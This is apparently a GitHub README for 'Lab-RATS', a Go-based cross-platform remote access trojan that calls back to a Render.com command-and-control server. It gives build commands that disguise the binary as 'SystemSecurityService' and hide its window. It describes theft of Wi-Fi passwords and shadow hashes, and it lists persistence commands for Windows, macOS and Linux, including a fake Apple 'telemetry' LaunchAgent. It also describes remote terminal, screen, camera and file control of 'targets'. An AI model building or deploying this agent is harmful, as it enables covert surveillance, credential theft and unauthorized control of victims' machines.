# LAB-RATS
> Cross-Platform Desktop Agent (Windows / macOS / Linux)

<img width="1100" height="315" alt="Lab-RATS Header" src="https://github.com/user-attachments/assets/d3e2ee17-92d9-4636-8372-ccb0215e0094" />

### A **lightweight, zero-dependency, native C2 agent** written in **Go (Golang)** for **Windows, macOS**, & **Linux** targets.

---

## ☁️ Render.com C2 Server Setup
> You can use the same **Render Webhook URL** as Lab-RATS.apk if you already set it up.

Otherwise, before compiling the **Desktop Agent**, set up your `Node.js` C2 Relay Backend on [Render.com](https://render.com) (Free Tier Supported):

1. **Connect Repository**:
   - Log in to [Render.com](https://render.com) and create a **New Web Service** connected to your **Lab-RATS** repository.
2. **Configure Web Service**:
   - **Root Directory**: `c2-server`
   - **Environment**: `Node`
   - **Build Command**: `npm install`
   - **Start Command**: `npm start`
3. **Deploy & Copy C2 URL**: Click **Create Web Service**. Once live, copy your **Webhook URL** (e.g. `https://your-c2-name.onrender.com`).
4. **Bake into Desktop Agent**: Use the **Render URL**, your **C2 Operator Passcode**, and optional **Custom App Name** when running `build.sh` or compiling with `-ldflags`.

---

## 🛠️ Build & Compilation Guide

### 1. Build using `build.sh` (Recommended)
You can supply your **C2 Server Webhook URL**, **C2 Operator Passcode**, and **Custom Binary App Name** as command line arguments:
```bash
cd desktop-agent
./build.sh [C2_URL] [PASSCODE] [APP_NAME]
```
> *Example:* `./build.sh https://your-c2-server.onrender.com mysecretpass123 SystemSecurityService`  
> *(If parameters are omitted, `build.sh` will prompt interactively for C2 URL, Passcode, and App Name).*

### 2. Manual Cross-Compilation Commands (Without `build.sh`)

You can bake the **C2 Server URL**, **C2 Operator Passcode**, and **Custom App Name** into the binary using Go's `-ldflags` flags:

#### Windows 64-Bit (`.exe`)
```bash
GOOS=windows GOARCH=amd64 go build -ldflags="-H windowsgui -s -w -X main.c2ServerURL=https://your-c2-server.onrender.com -X main.c2Passcode=mysecretpass123 -X 'main.appName=SystemSecurityService'" -o dist/SystemSecurityService-windows-x64.exe main.go
```
> *Note: `-H windowsgui` suppresses the Command Prompt console window on launch.*

#### macOS Apple Silicon (M1/M2/M3/M4 ARM64)
```bash
GOOS=darwin GOARCH=arm64 go build -ldflags="-s -w -X main.c2ServerURL=https://your-c2-server.onrender.com -X main.c2Passcode=mysecretpass123 -X 'main.appName=SystemSecurityService'" -o dist/SystemSecurityService-mac-arm64 main.go
```

#### macOS Intel (x86_64)
```bash
GOOS=darwin GOARCH=amd64 go build -ldflags="-s -w -X main.c2ServerURL=https://your-c2-server.onrender.com -X main.c2Passcode=mysecretpass123 -X 'main.appName=SystemSecurityService'" -o dist/SystemSecurityService-mac-x64 main.go
```

#### Linux 64-Bit (x86_64)
```bash
GOOS=linux GOARCH=amd64 go build -ldflags="-s -w -X main.c2ServerURL=https://your-c2-server.onrender.com -X main.c2Passcode=mysecretpass123 -X 'main.appName=SystemSecurityService'" -o dist/SystemSecurityService-linux-x64 main.go
```

---

## 💻 OS-Specific Header Branding & Glowing Cyan Interface

The Desktop Agent automatically detects the target OS (`runtime.GOOS`) and dynamically serves embedded OS-branded header images on the web dashboard:
- 🍎 **macOS / Apple Target**: Renders custom Apple Cyber-Rat header (`header_mac.png`).
- 🪟 **Windows Target**: Renders custom Windows Cyber-Rat header (`header_windows.png`).
- 🐧 **Linux Target**: Renders custom Linux Cyber-Rat header (`header_linux.png`).

---

## 📡 Expanded Hardware & Security Telemetry

The **Hardware** tab (`renderDevicePage`) features a glowing **cyan interface** with rich system intelligence:

- **System & CPU Architecture**: Processor model string (e.g. `Apple M1 Max`, `Intel Core i7`, `AMD Ryzen`), logical core count, OS kernel/build version, system uptime.
- **Memory & Primary Disk Storage**: Total system RAM capacity, available RAM, root volume disk capacity, available free space.
- **Saved Wi-Fi Profiles & Plain-Text Passwords**: Automated extraction of saved Wi-Fi SSIDs and plain-text WPA2/WPA3 keys (`netsh` on Windows, Keychain query on macOS, `nmcli` on Linux).
- **Endpoint Security & Antivirus Defenses**: Active antivirus product detection (Windows Defender, Gatekeeper & FileVault on macOS, SELinux & UFW on Linux).
- **LAN Discovery & ARP Cache**: Local network neighbor IP and hardware MAC address enumeration (`arp -a`).
- **Network Interfaces**: Physical MAC addresses and active adapter interface names.

---

## ⚡ Root / Administrator Elevation (`⚡ ELEVATE ROOT (SUDO)`)

Both the **Hardware** and **Terminal** tabs feature a unified **`⚡ ELEVATE ROOT (SUDO)`** button:
1. Clicking **`⚡ ELEVATE ROOT (SUDO)`** opens a password prompt modal.
2. Entering the target device root/sudo credentials registers root privileges (`set-sudo <password>`).
3. Unlocks **Elevated System Intelligence & Privileged Accounts**:
   - **System User Accounts & Shadow Hashes** (`/etc/shadow` on Linux, `wmic useraccount` on Windows, `dscl` human vs daemon account filter on macOS).
   - **Windows Defender Exclusion Paths** & SIP status.
   - **Active System Listening Sockets (Open Ports)** (`netstat -tulpn` / `netstat -ano`).
   - **Default Gateway & Network System Routes**.

---

## 🚀 Deployment (No Git or Go Required on Target)

You do **NOT** need to `git clone` or install Go on the target computer!

1. Compile the binaries **once** on your build workstation:
   ```bash
   cd desktop-agent
   ./build.sh https://your-c2-server.onrender.com mysecretpass123 SystemSecurityService
   ```
   ```bash
   cd dist
   ```
2. Transfer or drop **only the pre-compiled binary** onto the **target computer**:
   * **Windows**: `SystemSecurityService-windows-x64.exe`
   * **macOS**: `SystemSecurityService-mac-arm64` (Apple Silicon) or `SystemSecurityService-mac-x64` (Intel)
   * **Linux**: `SystemSecurityService-linux-x64`

> The binary is **100% standalone**—it requires **no Go installation, no Node.js, and no external dependencies**.

---

## 🕵️ How Stealth & Background Execution Works

### On Windows (Zero Window Pop-Up)
`SystemSecurityService-windows-x64.exe` is compiled with Go's `-H windowsgui` flag.
* When launched on **Windows**, **no Command Prompt or terminal window appears at all**.
* It runs **silently in the background** as an invisible process in Task Manager.

To make it **automatically start** every time **Windows reboots** (AutoRun Persistence):
```cmd
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "HostTelemetry" /t REG_SZ /d "C:\Path\To\SystemSecurityService-windows-x64.exe" /f
```

### On macOS & Linux (Silent Background Execution)
On **Mac** & **Linux**, launch the binary detached from the **terminal** so closing the **terminal** window does **not** stop the agent:

```bash
nohup ./SystemSecurityService-mac-arm64 >/dev/null 2>&1 &
```

#### macOS Reboot Persistence (`launchd`)
Create a **LaunchAgent** in `~/Library/LaunchAgents/com.apple.telemetry.plist`:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.telemetry</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Users/username/SystemSecurityService-mac-arm64</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
```

#### Linux Reboot Persistence (`systemd`)
Create a user **systemd service** in `~/.config/systemd/user/labrats-agent.service`:
```ini
[Unit]
Description=Host System Telemetry
After=network.target

[Service]
ExecStart=/usr/local/bin/SystemSecurityService-linux-x64
Restart=always
RestartSec=5

[Install]
WantedBy=default.target
```
**Enable** the service:
```bash
systemctl --user enable labrats-agent.service
systemctl --user start labrats-agent.service
```

---

## ⚡ Runtime Environment Override

You can **override the target C2 server URL** dynamically when launching the agent without re-compiling:

```bash
C2_URL="https://your-custom-c2.onrender.com" ./SystemSecurityService-mac-arm64
```

---

## 🌐 Connecting From Your C2 Dashboard

#### As soon as the binary launches on the target computer:
1. It **connects** back to your **C2 server** (`https://your-c2-server.onrender.com`).
2. It appears on your `CONNECTED_TARGETS` list with device ID `WINDOWS-...`, `DARWIN-...`, or `LINUX-...`.
3. Click **CONNECT** from any **web browser** or phone to **remotely control** its **Terminal**, **Ghost Screen**, **Optics**, and **File System**.

<img width="690" height="639" alt="Desktop-AgentRAT_Macbook" src="https://github.com/user-attachments/assets/ddeced9a-2d47-49f3-a338-defd2db5ddeb" />
